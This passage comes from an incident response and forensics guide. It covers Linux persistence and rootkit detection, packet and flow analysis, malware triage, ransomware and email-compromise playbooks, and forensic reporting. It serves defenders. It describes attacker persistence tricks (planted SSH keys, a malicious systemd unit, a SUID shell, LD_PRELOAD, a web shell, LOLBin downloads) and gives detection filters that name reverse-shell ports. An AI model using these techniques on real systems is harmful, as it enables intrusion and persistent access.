- Also: commands run AS root appear in /root/.bash_history

~/.ssh/authorized_keys
- SSH public keys allowed to login as this user
- Attacker adds their public key here for persistent passwordless SSH
- CRITICAL: Check this on EVERY user account, especially root

/etc/ssh/sshd_config
- SSH server configuration
- Attacker changes: PermitRootLogin yes, PasswordAuthentication yes
- Or adds: AuthorizedKeysFile /tmp/.keys (pointing to attacker-controlled file)

/etc/systemd/system/
/lib/systemd/system/
- Systemd service unit files
- Attacker installs malicious service for persistence
- Looks like: /etc/systemd/system/network-monitor.service
  [Service] ExecStart=/usr/local/bin/.netmon

/tmp/ and /var/tmp/ and /dev/shm/
- World-writable directories — common malware staging areas
- /dev/shm is in memory (tmpfs) — writes here never touch disk!
- Check for unusual executables, downloaded tools
- Check modification times: ls -la --time-style=full-iso /tmp/

/proc/[pid]/
- Virtual filesystem exposing live kernel data per process
- /proc/[pid]/exe -> symlink to executable (even if deleted from disk!)
- /proc/[pid]/cmdline -> command line arguments
- /proc/[pid]/maps -> memory mappings (shows injected libraries)
- /proc/[pid]/fd/ -> open file descriptors
- /proc/[pid]/net/tcp -> network connections of this process
- /proc/[pid]/environ -> environment variables

Malware detection via /proc:
# Find deleted executables still running:
ls -la /proc/*/exe 2>/dev/null | grep "(deleted)"
# Output: lrwxrwxrwx 1 root root 0 Mar 15 /proc/4521/exe -> /tmp/malware (deleted)
# The malware deleted itself from /tmp but is still running!
# You can recover it: cp /proc/4521/exe /evidence/recovered_malware.bin
```

**Linux Persistence Mechanisms**

```bash
# 1. Crontab backdoor
crontab -l -u root                  # root's crontab
for user in $(cut -f1 -d: /etc/passwd); do echo "=== $user ==="; crontab -l -u $user 2>/dev/null; done

# 2. Systemd service
systemctl list-units --type=service --all
# Look for unfamiliar service names
# Then:
systemctl cat suspicious-service    # show the unit file content
cat /etc/systemd/system/suspicious-service.service

# 3. RC scripts (older systems)
ls -la /etc/rc*.d/
ls -la /etc/init.d/

# 4. SSH authorized_keys
find / -name authorized_keys 2>/dev/null
cat /root/.ssh/authorized_keys
# Compare known keys against current list

# 5. SUID binaries (attacker may add SUID bit to shell)
find / -perm -4000 -type f 2>/dev/null
# SUID means "run as file owner" — SUID bash = instant root
# Legitimate SUID: sudo, passwd, ping, etc.
# Suspicious: bash, sh, python, vim, anything in /tmp/

# 6. LD_PRELOAD and shared library hijacking
# Check /etc/ld.so.preload (malicious library loaded before all others)
cat /etc/ld.so.preload

# 7. Profile scripts (run on login)
cat /etc/profile
cat /etc/bashrc
cat ~/.bashrc
cat ~/.bash_profile
# Attacker adds malicious command that runs every time user logs in
```

### Linux Filesystem Timeline Analysis

**MACB Timestamps in Linux**

```
M = Modified     (file content last changed)     -> mtime
A = Accessed     (file last read)                -> atime
C = Changed      (inode metadata changed)        -> ctime (NOT creation time!)
B = Birth        (file creation time)            -> crtime (ext4 only)

Note: "C" is NOT Creation time — it is Change time (when inode was last modified)
Many analysts confuse this! Creation time is "B" (Birth) on ext4.
```

**Building a Supertimeline with log2timeline/plaso**

```bash
# log2timeline is the Swiss Army knife of timeline creation
# It parses dozens of artifact types and creates a unified timeline

# Installation (Kali Linux):
sudo apt install plaso
# or
pip3 install plaso

# Create timeline from disk image:
log2timeline.py --output-module=json \
    --storage-file=/evidence/timeline.plaso \
    --artifact=LinuxAuditLogFiles,LinuxPasswd,LinuxCronTab,LinuxSysLog \
    /dev/loop0  # or mounted image path

# For Windows evidence:
log2timeline.py --storage-file=/evidence/win_timeline.plaso \
    /path/to/windows_image.E01

# Convert to CSV for analysis:
psort.py -o l2tcsv \
    -w /evidence/timeline.csv \
    /evidence/timeline.plaso

# Filter to specific time range:
psort.py -o l2tcsv \
    -w /evidence/filtered.csv \
    --slice "2024-03-15T00:00:00" \
    --slice-size 86400 \
    /evidence/timeline.plaso

# Using The Sleuth Kit for filesystem timeline:
# Step 1: Extract file system metadata to body file
fls -r -m / disk_image.dd > bodyfile.txt

# Step 2: Create timeline (mactime format)
mactime -b bodyfile.txt -d > timeline.txt

# Step 3: Filter to time of incident:
mactime -b bodyfile.txt -d -z UTC 2024-03-15 2024-03-16 > incident_timeline.txt
```

### Detecting Linux Rootkits

```bash
# rkhunter (Rootkit Hunter)
rkhunter --check --sk --rwo
# --sk = skip keypress, --rwo = report warnings only

# chkrootkit
chkrootkit
# Checks for known rootkit signatures, suspicious files, hidden processes

# AIDE (Advanced Intrusion Detection Environment)
# File integrity monitoring — must be initialized BEFORE compromise
aide --init          # create baseline database
aide --check         # compare current state to baseline
# Any modification to monitored files is reported

# Manual rootkit detection:

# Compare /proc vs ps (hidden processes):
# Count processes in /proc:
ls /proc | grep -E '^[0-9]+$' | wc -l
# Count processes from ps:
ps aux | wc -l
# Different counts = possibly hidden processes

# Check for hidden kernel modules:
# Legitimate way:
lsmod
# Another way (should match):
cat /proc/modules
# Direct from kernel:
cat /sys/module/*/uevent 2>/dev/null | grep MODULE | wc -l

# Look for userland rootkit hooks (LD_PRELOAD):
cat /etc/ld.so.preload
# Should be empty on most systems
# Any entry here is a shared library loaded before everything else = massive red flag

# Check for modified system binaries:
# If you have package manager with checksums:
rpm -Va 2>/dev/null | grep -E "^..5" | grep -v "^..5....c"  # RPM-based
debsums -ca 2>/dev/null | grep FAILED                         # Debian-based

# Check /proc/[pid]/maps for unexpected library loads in system processes:
cat /proc/1/maps   # init/systemd
# Look for libraries from /tmp/, /dev/shm/, unusual paths
```

---

## 6. Network Forensics

### Why Network Forensics Catches What Endpoint Forensics Misses

An attacker can cover tracks on the endpoint — delete logs, clear history, wipe files. But if you captured network traffic, you have evidence that cannot be retroactively destroyed. Network forensics is the other half of the story.

Even without full packet capture (which requires significant storage), network flow data (NetFlow, IPFIX) provides metadata about every connection: who talked to whom, for how long, how many bytes transferred. This is enough to detect data exfiltration, C2 beaconing, and lateral movement.

### Wireshark Packet Analysis

```
FUNDAMENTAL WIRESHARK SKILLS FOR IR:

DISPLAY FILTER SYNTAX (case-sensitive):
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

# Protocol filters:
tcp          -> all TCP traffic
udp          -> all UDP traffic
http         -> HTTP traffic
dns          -> DNS queries and responses
tls          -> TLS/SSL traffic (encrypted, but headers visible)
icmp         -> ICMP (ping, but also ICMP tunneling!)
smb          -> SMB file sharing
ftp          -> FTP transfers

# IP address filters:
ip.addr == 192.168.1.100       -> traffic to OR from this IP
ip.src == 192.168.1.100        -> traffic FROM this IP
ip.dst == 192.168.1.100        -> traffic TO this IP
ip.addr == 10.0.0.0/24         -> entire subnet

# Port filters:
tcp.port == 4444               -> TCP port 4444 (common reverse shell)
tcp.dstport == 443             -> HTTPS traffic
tcp.srcport > 1024             -> high-numbered source ports

# HTTP-specific:
http.request.method == "POST"              -> POST requests only
http.request.uri contains "cmd"            -> URIs with "cmd"
http.response.code == 200                  -> successful responses
http.user_agent contains "curl"            -> curl requests
http.host contains "evil.com"              -> specific host

# Combining filters:
ip.addr == 185.220.101.45 && tcp.port == 443    -> specific C2 traffic
http.request.method == "POST" && http.request.uri contains "/upload"

# Find large transfers (potential exfiltration):
tcp.len > 10000                -> large TCP segments

# Time-based filters:
frame.time >= "2024-03-15 02:30:00" && frame.time <= "2024-03-15 03:00:00"
```

**Following TCP Streams**

```
Right-click on a TCP packet -> Follow -> TCP Stream

This reassembles the full conversation between client and server.
Useful for:
- Reading HTTP request/response content
- Seeing plaintext credentials (HTTP, FTP, Telnet)
- Identifying command execution in web shells
- Seeing data being exfiltrated

Example: Web shell interaction visible in TCP stream:
→ POST /images/update.php HTTP/1.1
→ cmd=whoami
← HTTP/1.1 200 OK
← nt authority\system
```

**Extracting Files from PCAP**

```
Wireshark: File > Export Objects > HTTP (or SMB, etc.)
This extracts all files transferred over HTTP in the capture.

# Using tshark (command-line Wireshark):
tshark -r capture.pcap --export-objects http,/output/dir/

# NetworkMiner (GUI) — automatically extracts:
# - Files transferred
# - Images
# - Credentials (if unencrypted)
# - Session information
# On Kali: networkMiner or download from netresec.com

# Using tcpflow to extract TCP streams:
tcpflow -r capture.pcap -o /output/dir/
# Each TCP connection becomes a separate file
```

**TLS Decryption**

Modern HTTPS traffic is encrypted. But you can decrypt it IF you have the pre-master secret log.

```bash
# In Chrome/Firefox: Set environment variable before starting browser
export SSLKEYLOGFILE=/tmp/ssl-keys.log
google-chrome &
# All TLS session keys are logged to /tmp/ssl-keys.log

# In Wireshark:
# Edit -> Preferences -> Protocols -> TLS -> (Pre)-Master-Secret log filename
# Point to /tmp/ssl-keys.log
# Now all HTTPS traffic in your capture is decrypted!

# For malware analysis in a VM:
# Set SSLKEYLOGFILE before running the suspicious program
# Capture traffic with tcpdump or Wireshark
# TLS keys captured = C2 traffic decrypted
```

### Zeek Log Analysis

Zeek (formerly Bro) is a network security monitor that parses network traffic and generates structured, human-readable logs. It is installed on network taps and generates logs for every connection.

```
+--------------------------------------------------------------+
|                    ZEEK LOG FILES                            |
+--------------------------------------------------------------+
|                                                              |
|  conn.log — ALL network connections                          |
|  Fields: ts, uid, id.orig_h, id.orig_p, id.resp_h,          |
|           id.resp_p, proto, service, duration, orig_bytes,   |
|           resp_bytes, conn_state                             |
|                                                              |
|  Example C2 beaconing in conn.log:                           |
|  ts            src_ip         dst_ip          bytes duration |
|  1710468001    10.0.0.50      185.220.101.45  512   60.2s    |
|  1710468301    10.0.0.50      185.220.101.45  512   60.1s    |
|  1710468601    10.0.0.50      185.220.101.45  512   60.3s    |
|  (Every 300 seconds, exactly — this is a C2 beacon!)         |
|                                                              |
|  dns.log — DNS queries and responses                         |
|  Fields: ts, uid, query, qtype, rcode, answers              |
|                                                              |
|  Example DGA (Domain Generation Algorithm) in dns.log:       |
|  ts          query                          rcode            |
|  1710468001  akq2hf9xs.com                 NXDOMAIN         |
|  1710468002  bfr8kl3qw.com                 NXDOMAIN         |
|  1710468003  cjp1nm7tz.com                 NXDOMAIN         |
|  1710468004  dks4po9uy.com                 NXDOMAIN         |
|  (Random-looking domains = malware trying to reach C2)       |
|                                                              |
|  http.log — HTTP transactions                                |
|  Fields: ts, uid, host, uri, method, status_code,           |
|           user_agent, request_body_len, response_body_len   |
|                                                              |
|  files.log — file transfers                                  |
|  Fields: ts, uid, fuid, source, filename, mime_type,        |
|           md5, sha1, sha256                                  |
|                                                              |
|  ssl.log — TLS connections                                   |
|  Fields: ts, uid, server_name (SNI), subject, issuer,       |
|           ja3, ja3s                                          |
|  JA3 fingerprint: fingerprints TLS client behavior          |
|  Same malware family = same JA3 across deployments          |
|                                                              |
|  weird.log — protocol anomalies                              |
|  ssh.log — SSH connections (duration, direction)             |
|  notice.log — Zeek alerts from policy scripts               |
+--------------------------------------------------------------+
```

**Zeek Analysis Commands**

```bash
# Search for connections to specific IP:
grep "185.220.101.45" conn.log | zeek-cut ts id.orig_h id.resp_h proto service duration orig_bytes resp_bytes

# Find long-duration connections (persistent C2):
zeek-cut ts id.orig_h id.resp_h duration < conn.log | awk '{if ($4 > 3600) print}' | sort -k4 -rn

# Find beaconing — connections at regular intervals:
# Group by src+dst pair, calculate interval between connections
# Tools: BeaconHunter, RITA (Real Intelligence Threat Analytics)
rita import conn.log /path/to/zeek/logs/
rita html-report /output/
# RITA scores connections for beaconing behavior

# Find large data transfers (exfiltration):
zeek-cut id.orig_h id.resp_h resp_bytes < conn.log | awk '{if ($3 > 10000000) print}' | sort -k3 -rn
# Shows connections where >10MB was sent to external IP

# DNS analysis — find DGA domains:
zeek-cut query < dns.log | sort | uniq -c | sort -rn | head 50
# High-frequency failed queries to random-looking domains = DGA

# JA3 fingerprint hunting:
zeek-cut ja3 id.orig_h server_name < ssl.log | grep "<known_malware_ja3>"
# JA3 database: ja3er.com, SSL Blacklist
```

### NetFlow Analysis — Detecting C2 Beaconing

NetFlow is metadata about network conversations — not the content, just the fact that a connection happened, when, how long, and how many bytes.

```
+----------------------------------------------------------+
|              C2 BEACONING DETECTION IN NETFLOW           |
+----------------------------------------------------------+
|                                                          |
|  NORMAL TRAFFIC PATTERN (HTTP browsing):                 |
|  Irregular intervals, varying sizes                      |
|  10:01:15 -> server1.com  2,450 bytes                    |
|  10:01:18 -> server2.com  145,234 bytes                  |
|  10:04:44 -> server3.com  3,211 bytes                    |
|  10:07:12 -> server1.com  12,455 bytes                   |
|                                                          |
|  C2 BEACON PATTERN (malware checking in):                |
|  Regular intervals, consistent sizes                     |
|  02:00:00 -> 185.220.101.45:443  512 bytes               |
|  02:05:00 -> 185.220.101.45:443  512 bytes               |
|  02:10:00 -> 185.220.101.45:443  512 bytes               |
|  02:15:00 -> 185.220.101.45:443  512 bytes               |
|  (Every 300 seconds, exactly 512 bytes = C2 heartbeat)   |
|                                                          |
|  JITTER (evading detection):                             |
|  Sophisticated malware adds random delay (jitter):       |
|  02:00:00 -> 185.220.101.45:443  512 bytes               |
|  02:05:17 -> 185.220.101.45:443  512 bytes               |
|  02:10:03 -> 185.220.101.45:443  512 bytes               |
|  02:15:44 -> 185.220.101.45:443  512 bytes               |
|  (Still regular ~5 minutes, small random offset)         |
|  RITA detects this with statistical analysis             |
+----------------------------------------------------------+
```

---

## 7. Malware Triage in IR

### Initial Malware Triage — The First 30 Minutes

When malware is discovered, you do not immediately reverse-engineer it. Triage first — get enough information to understand severity and scope, so you can make response decisions.

```
+----------------------------------------------------------+
|              MALWARE TRIAGE WORKFLOW                     |
+----------------------------------------------------------+
|                                                          |
|  1. HASH THE SAMPLE                                      |
|  md5sum malware.exe                                      |
|  sha256sum malware.exe                                   |
|                                                          |
|  2. LOOK UP THE HASH (before running anything!)          |
|  VirusTotal: https://www.virustotal.com                  |
|  MalwareBazaar: https://bazaar.abuse.ch                  |
|  VirusShare: https://virusshare.com                      |
|  ANY.RUN: https://app.any.run                            |
|  If detected by 40/70 AV engines = it's known malware   |
|  If 0/70 = custom/novel malware (more dangerous!)        |
|                                                          |
|  3. EXTRACT STRINGS                                      |
|  strings malware.exe                                     |
|  strings -n 8 malware.exe (min 8 chars)                  |
|  strings -el malware.exe  (Unicode/UTF-16LE strings)     |
|                                                          |
|  Look for in strings output:                             |
|  - URLs: http://, https://, ftp://                       |
|  - IP addresses: regex \d+\.\d+\.\d+\.\d+               |
|  - Domain names                                          |
|  - File paths (staging locations)                        |
|  - Registry keys (persistence mechanisms)                |
|  - Error messages (reveals programming language/SDK)     |
|  - Mutex names (check if running)                        |
|  - Commands (cmd.exe, powershell.exe)                    |
|                                                          |
|  strings malware.exe | grep -E "https?://"               |
|  strings malware.exe | grep -E "\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}" |
|                                                          |
|  4. BASIC STATIC ANALYSIS                                |
|  file malware.exe       (confirm it's really an EXE)     |
|  exiftool malware.exe   (metadata, compile time, etc.)   |
|  pecheck malware.exe    (PE header analysis)             |
|  # Or:                                                   |
|  python3 -c "import pefile; pe=pefile.PE('malware.exe'); pe.print_info()" |
|                                                          |
|  PE header reveals:                                      |
|  - Compile timestamp (may be fake but check)             |
|  - Imported DLLs and functions (what can it do?)         |
|    WS2_32.dll = network (C2 communication)               |
|    ADVAPI32.dll = registry, crypto, services             |
|    kernel32.dll = process/file operations                |
|  - Sections (unusual sections = packed/obfuscated)       |
|  - Entropy (>7.0 = packed/encrypted content)             |
|                                                          |
|  5. SANDBOX ANALYSIS                                     |
|  Submit to automated sandbox:                            |
|  - ANY.RUN (interactive): https://app.any.run            |
|  - Joe Sandbox: https://www.joesandbox.com               |
|  - Triage: https://tria.ge                               |
|  - Hybrid Analysis: https://www.hybrid-analysis.com      |
|                                                          |
|  Sandbox reports provide:                                |
|  - Network connections made (C2 IPs/domains)             |
|  - Files dropped/modified                                |
|  - Registry changes                                      |
|  - Processes spawned                                     |
|  - Screenshots of behavior                               |
|  - MITRE ATT&CK technique mapping                        |
+----------------------------------------------------------+
```

### Ransomware Incident Response — From First Call to Recovery

Ransomware IR is the most common high-severity incident type today. Here is a complete playbook:

```
PHASE 1: DISCOVERY (first 0-2 hours)

First contact: User calls helpdesk "my files are all encrypted and there's
a ransom note on my desktop"

IMMEDIATE ACTIONS (do these in this order):
1. Do NOT reboot the affected system
2. Do NOT try to run antivirus or "clean" anything yet
3. Do NOT pay the ransom yet (maybe never)
4. Isolate the machine:
   - Physically unplug ethernet cable (do NOT use OS tools to disconnect — 
     ransomware may detect network disconnect and speed up encryption)
   - If on WiFi, physically remove or disable WiFi adapter
   - Keep machine powered on (memory evidence, may still be encrypting)
5. Photograph the screen (ransom note, file extensions)
6. Call IR lead — this is a P1
7. Call cyber insurance carrier (they have incident response resources)

PHASE 2: SCOPE (hours 2-6)

Identify the ransomware family:
- Look at the ransom note (usually has a name or URL)
- Look at the encrypted file extension: .lockbit, .ryuk, .conti, etc.
- Upload ransom note to: id-ransomware.malwarehunterteam.com
- Check for free decryptors: no-ransom.org (from Kaspersky + Europol)

Example: Ryuk ransomware
- File extension: .ryuk
- Ransom note: RyukReadMe.txt
- Family: Ryuk (Wizard Spider group)
- Typical entry point: Emotet -> TrickBot -> Ryuk
- Known for targeting backups first

Determine patient zero:
- Which system was encrypted FIRST? (lowest timestamps)
- How did it get there? (phishing email, RDP, vulnerability?)
- Check EDR telemetry for suspicious activity in the 2-4 weeks before
  (ransomware groups typically dwell 2-4 weeks before detonating)

Determine scope:
- How many systems are encrypted?
- Are domain controllers affected? (catastrophic)
- Are backup servers affected? (critical)
- Are cloud backups affected?
- Is the Active Directory still functional?
- Which data was encrypted? (assess regulatory notification requirements)

PHASE 3: DECISION (hours 6-12)

Backup assessment:
- Are offline/cloud backups intact? When are they from?
- Are VSS (Volume Shadow Copies) intact? Ransomware often deletes these:
  vssadmin list shadows
  wmic shadowcopy list brief
- If good backups exist from last 24 hours: restore route is viable
- If backups are also encrypted: either pay or rebuild from scratch

Pay or don't pay?
- CISA, FBI, and most security firms advise: do NOT pay
- Reasons not to pay:
  * No guarantee you get the decryption key
  * You may get a broken decryptor
  * You fund further attacks
  * You may be paying a sanctioned entity (OFAC violation risk)
  * Paying puts you on a "good payer" list = attacked again
- Reasons some organizations pay:
  * Backups are also encrypted
  * Data would take months to recreate
  * Cost of downtime exceeds ransom
  * Critical systems (hospital) need immediate restoration
- If considering payment: consult legal counsel and cyber insurance first

PHASE 4: RECOVERY

Rebuild strategy:
1. Identify clean "gold" images for servers and workstations
2. Build new infrastructure in an ISOLATED network segment
3. Restore from last known clean backup
4. DO NOT reconnect to production network until you have identified and 
   closed the initial access vector (patch the vulnerability, reset 
   compromised credentials, etc.)
5. Restore in priority order:
   a. Domain controllers (everything depends on AD)
   b. DNS servers
   c. Core infrastructure (file servers, email)
   d. Business-critical applications
   e. User workstations
6. Validate each system before reconnecting
7. Monitor intensely for 30+ days (attackers often have secondary access)

PHASE 5: POST-INCIDENT

Root cause analysis:
- How did initial access happen? (phishing, RDP, vulnerability)
- What vulnerability was exploited?
- How did attacker move laterally?
- Why did backups fail (if they did)?

Preventive measures for ransomware:
- Immutable backups (3-2-1 rule: 3 copies, 2 media types, 1 offsite)
- Network segmentation (ransomware cannot jump VLAN boundaries without credentials)
- EDR on all endpoints (behavioral detection catches ransomware early)
- Disable RDP externally or put behind VPN + MFA
- Regular patching (patch within 48 hours for critical vulnerabilities)
- Email filtering and phishing training
```

### Business Email Compromise (BEC) IR

BEC is one of the highest-dollar cybercrimes — the FBI's IC3 reports billions in losses annually. A single wire transfer fraud can cost millions.

```bash
# Step 1: Identify and contain compromised account
# Immediately reset password:
Set-MsolUserPassword -UserPrincipalName jsmith@company.com -NewPassword "T3mpP@ss!" -ForceChangePassword $true

# Revoke all active sessions (kicks attacker out):
Revoke-AzureADUserAllRefreshToken -ObjectId <user_object_id>
# Or in Microsoft 365 admin center: Revoke sessions

# Step 2: Check email forwarding rules (most critical)
# Attackers set forwarding rules to keep receiving email after password reset
Get-InboxRule -Mailbox jsmith@company.com | 
    Select-Object Name, Description, ForwardTo, ForwardAsAttachmentTo, RedirectTo, DeleteMessage

# If forwarding rule found: remove it immediately
Remove-InboxRule -Identity "<rule_identity>" -Mailbox jsmith@company.com

# Step 3: Check inbox rules hiding security notifications
Get-InboxRule -Mailbox jsmith@company.com | 
    Where-Object {$_.MoveToFolder -ne $null -or $_.DeleteMessage -eq $true}

# Common attacker rules:
# - "Move messages with 'Security' in subject to Deleted Items"
# - "Delete messages from security@company.com"
# - "Forward all messages to external-attacker@gmail.com"

# Step 4: Check OAuth app consent grants
# Attacker may have granted a malicious OAuth app access to the mailbox
# This persists even after password change!
Get-AzureADServicePrincipal | Where-Object {$_.AppId -notin $approvedAppIds}

# Remove malicious OAuth app:
Remove-AzureADServicePrincipal -ObjectId <app_object_id>

# Step 5: Pull Unified Audit Log
Search-UnifiedAuditLog -StartDate (Get-Date).AddDays(-90) \
    -EndDate (Get-Date) \
    -UserIds jsmith@company.com \
    -ResultSize 5000 | 
    Select-Object CreationDate, Operations, AuditData | 
    Export-Csv jsmith_audit.csv

# Operations to focus on:
# MailItemsAccessed - what emails were read
# Send - what emails were sent from the account
# FileDownloaded - files accessed in SharePoint/OneDrive
# UserLoggedIn - where and when the account logged in

# Step 6: Notify finance
# Check for any recent wire transfer requests or invoice modifications
# Contact your bank's fraud department if any transfers occurred
# Wire transfers can sometimes be recalled within hours if caught quickly
```

---

## 8. Forensic Reporting & Legal Considerations

### The Forensic Report — Structure and Requirements

A forensic report is not just a technical document. It may be read by judges, juries, opposing counsel, regulators, and executives who have no technical background. The analyst's ability to write clearly and precisely is as important as their analytical skills.

**Report Structure for Legal Proceedings**

```
FORENSIC REPORT STRUCTURE:

1. EXECUTIVE SUMMARY (1-2 pages)
   - What happened, in plain English
   - Key findings (what did the attacker do)
   - Impact (what data was accessed, what systems affected)
   - Confidence level in findings
   - Written for non-technical audience

2. SCOPE AND OBJECTIVES
   - What systems were analyzed
   - Time period of investigation
   - What questions were asked to be answered
   - What was NOT analyzed (important for managing expectations)

3. METHODOLOGY
   - Tools used (name, version, validation)
   - Order of operations
   - Chain of custody handling
   - Why this methodology is sound and accepted in the field

4. TECHNICAL FINDINGS
   - Narrative of attacker activity (what happened in order)
   - Supporting evidence for each finding
   - Artifacts cited with exact locations, timestamps, hashes
   - Limitation acknowledgments (what you could not determine)

5. TIMELINE
   - Chronological table of all significant events
   - Each event tied to specific evidence artifact
   - UTC timestamps (always convert to UTC!)

6. CONCLUSIONS
   - Answers to the original investigation questions
   - What can be stated with certainty vs. inference
   - Confidence levels stated explicitly

7. APPENDICES
   - Hash values of all evidence examined
   - Tool validation information
   - Full artifact extracts (raw data)
   - Glossary of technical terms
   - Investigator qualifications/CV
```

**Expert Witness Considerations**

If you may testify as an expert witness:
- Document EVERYTHING — opposing counsel will challenge your methodology
- Never overstate conclusions — "consistent with" not "proves"
- Know your tools — be able to explain how Volatility detects process injection
- Maintain objectivity — follow the evidence, do not advocate for a side
- Prepare for Daubert challenges (is your methodology scientifically valid?)

**Chain of Custody in Legal Context**

A broken chain of custody does not automatically make evidence inadmissible — but it gives opposing counsel ammunition to challenge it. Courts evaluate the weight of evidence, and a complete, unbroken chain strengthens that weight significantly.

```
CHAIN OF CUSTODY FAILURE SCENARIOS:

1. Evidence stored in unsecured location:
   "The hard drive sat in the analyst's car overnight"
   -> Opposing counsel argues: could have been modified

2. No hash verification:
   "We copied the drive but didn't verify the hash matched"
   -> Opposing counsel argues: copy may not be accurate

3. Analysis performed on original:
   "We ran Autopsy directly on the original drive"
   -> Opposing counsel argues: analysis itself modified evidence

4. Missing transfer documentation:
   "We don't know who had the drive between March 15 and March 18"
   -> Opposing counsel argues: three days unaccounted for

PREVENTION:
- Document every handoff in writing, signed by both parties
- Use evidence bags with tamper-evident seals
- Photograph evidence at every stage
- Always verify hashes before and after transfers
- Never work on originals — always forensic copies
```

**e-Discovery and Legal Hold**

When litigation is anticipated:
- **Legal hold**: immediately notify all relevant custodians to preserve documents
- **Do NOT** run your normal data destruction policies (automatic email deletion, log rotation)
- **Preserve in place** where possible (less risk of inadvertent modification)
- **Collect** only what is necessary (minimize scope creep)
- Work with legal counsel on what must be preserved
- GDPR complication: legal hold may conflict with right to erasure — legal counsel navigates this

**GDPR and Cross-Border Forensics**

Forensic investigations do not respect national borders, but laws do.

- **GDPR (EU)**: Personal data may only be transferred outside the EU under specific conditions. Forensic evidence containing EU citizens' data may require Standard Contractual Clauses or adequacy decision to transfer to US-based IR firm.
- **Data Sovereignty**: Some countries (Germany, France, Russia, China) have laws requiring certain data to remain within their borders. Cloud forensics may be restricted.
- **Law Enforcement Coordination**: Cross-border criminal investigations require Mutual Legal Assistance Treaties (MLATs) — slow (months to years), complex.
- **Notification Requirements**: Breach notification laws vary: GDPR = 72 hours, California CCPA = expedient notification, HIPAA = 60 days. During an IR, understanding which laws apply determines your reporting timeline.

---

## 9. Alex & Jordan Expert Discussion

*Alex is a senior IR practitioner with 15 years of experience, currently a director at a global DFIR consultancy. Jordan is a forensics analyst with deep technical expertise, specializing in memory forensics and malware analysis. This conversation happened over coffee after a particularly grueling ransomware response.*

---

**Alex:** Jordan, I want to settle a debate I keep having with clients. When I arrive on-scene at a breach, everyone wants to talk about disk forensics — image the drives, run Autopsy, look at files. But I keep pushing for memory first. Am I right to do that?

**Jordan:** You're absolutely right, and the reason is simple: adversaries have adapted. Ten years ago, malware wrote itself everywhere — registry, files, startup folders. You could find it by looking at the disk. Now the best malware is fileless. It lives in PowerShell, gets injected into legitimate processes, and never touches the disk in any meaningful way. If you skip memory and go straight to disk, you might find nothing.

**Alex:** Give me a concrete example of what we'd find in memory that we'd miss on disk.

**Jordan:** Last month we had a Cobalt Strike case. The initial stager was a Word document with a macro. The macro ran PowerShell that downloaded the Cobalt Strike beacon directly into memory using a reflective loader. The beacon injected itself into explorer.exe. From a disk perspective? You'd see the Word doc, the PowerShell event log entry if script block logging was enabled, and that's it. The actual beacon executable was never written to disk. In memory we found the entire beacon, the C2 configuration including the callback domain, and the encryption keys it was using.

**Alex:** That's the dream scenario. What about when memory forensics disappoints?

**Jordan:** Two main scenarios. One: the system rebooted before we got there. Memory is gone. This is why we tell clients "do not reboot" the second they suspect a compromise, but sometimes they've already done it by the time they call us. Two: the attacker used a hypervisor-based rootkit or hardware attack — something that runs below the OS. Volatility won't see it because it is reading memory through the same compromised OS layer. Those are rare but they exist.

**Alex:** Let's talk ransomware — the question clients always ask: pay or not pay?

**Jordan:** [sighs] There's no universal answer. The FBI says don't pay. I understand why — it funds criminal enterprises and you might not get your data back. But I've seen situations where the hospital's patient records were encrypted and the choice was literally: pay ransom or patients can't get their records for life-threatening situations. In those cases, you have to balance the theoretical harm of funding criminals against the concrete, immediate harm of not being able to provide medical care.

**Alex:** What's your framework for making that decision?

**Jordan:** First, is there a free decryptor? Check no-ransom.org before anything else. Second, how good are your backups? If you can restore from yesterday's backup with 24 hours of work, paying is silly. Third, what did they actually encrypt? If they've already exfiltrated your customer database and they're threatening to publish it — that's a different problem than just encryption, and paying doesn't make the exfiltration go away. Fourth, who are you dealing with? Some ransomware groups like Conti or LockBit have a reputation for actually providing working decryptors — they know their business model depends on it. Others are straight scammers.

**Alex:** The exfiltration angle is important. People focus on the encryption but miss the data theft.

**Jordan:** Exactly. We now call this "double extortion" — they encrypt your data AND steal it and threaten to publish it on their leak site. REvil, Conti, LockBit — they all have leak sites. So even if you restore from backups, you still have a breach notification problem because the data is in the attacker's hands. Paying the ransom doesn't fix that either, by the way. You're trusting criminals to delete the data. Do you trust that?

**Alex:** Let's talk about something clients rarely think about: anti-forensics. Attackers are getting much better at covering their tracks. What are you seeing?

**Jordan:** It's a spectrum. Script kiddies do nothing — they leave everything everywhere and we find them in 20 minutes. Mid-tier attackers do basic stuff: clear Windows event logs, delete command history, maybe timestomp some files. Nation-state actors are the real challenge.

**Alex:** What does nation-state anti-forensics look like?

**Jordan:** We've seen memory-only implants that check for forensics tools before executing. If they detect Wireshark, Process Monitor, or any sandbox artifacts — they exit cleanly. We've seen malware that patches the kernel's ETW (Event Tracing for Windows) to blind security tools. We've seen attackers who use only built-in Windows tools — LOLBins, living off the land — so there's no malware to find on disk. certutil to download, regsvr32 to execute, wmic for lateral movement, PowerShell for everything else. All signed Microsoft binaries. Nothing to hash-match.

**Alex:** How do you catch LOLBin attacks if there's no malware?

**Jordan:** Behavioral analysis. You look at what the binary is DOING, not what it IS. certutil should be used occasionally to check certificate revocation. If you see certutil downloading a 40MB file from an external URL at 2am, that's wrong regardless of the fact that certutil is a legitimate signed Microsoft binary. This is where your Sysmon configuration becomes critical — logging process creation with full command line, network connections, file creation by process — then hunting for anomalous behavior patterns.

**Alex:** Speaking of which, let's talk about cloud forensics. More and more of our clients have gone cloud-first and the old playbook doesn't apply.

**Jordan:** Cloud forensics is a different world. The fundamental challenge is that in traditional IR, you own the hardware. You can image the disk, dump memory, capture network traffic. In cloud, you share the hardware with thousands of other customers, and the cloud provider controls access to the underlying infrastructure.

**Alex:** So what can we actually do in AWS or Azure?

**Jordan:** It depends on the service. For EC2 instances, you CAN take EBS volume snapshots — that's your disk image equivalent. You CANNOT dump memory directly without installing an agent inside the instance first. For Lambda or serverless, there's essentially nothing to image — the execution environment is ephemeral by design. For container workloads on ECS or Kubernetes, the container filesystem may be gone by the time you investigate. Your logs are your primary evidence.

**Alex:** What logs does AWS provide?

**Jordan:** CloudTrail is your best friend — it logs every API call in the AWS account. Who created that EC2 instance? CloudTrail knows. Who modified that security group? CloudTrail knows. Who downloaded that S3 object? CloudTrail knows — if data events are enabled, which they're not by default and cost extra. VPC Flow Logs give you network metadata similar to NetFlow. GuardDuty gives you threat detection — it's like a built-in IDS for your cloud environment. But here's the problem: if the attacker compromised your AWS root account or an admin IAM role, they could disable CloudTrail logging. Always check if logging was disabled.

**Alex:** That's a critical point. How do you detect CloudTrail tampering?
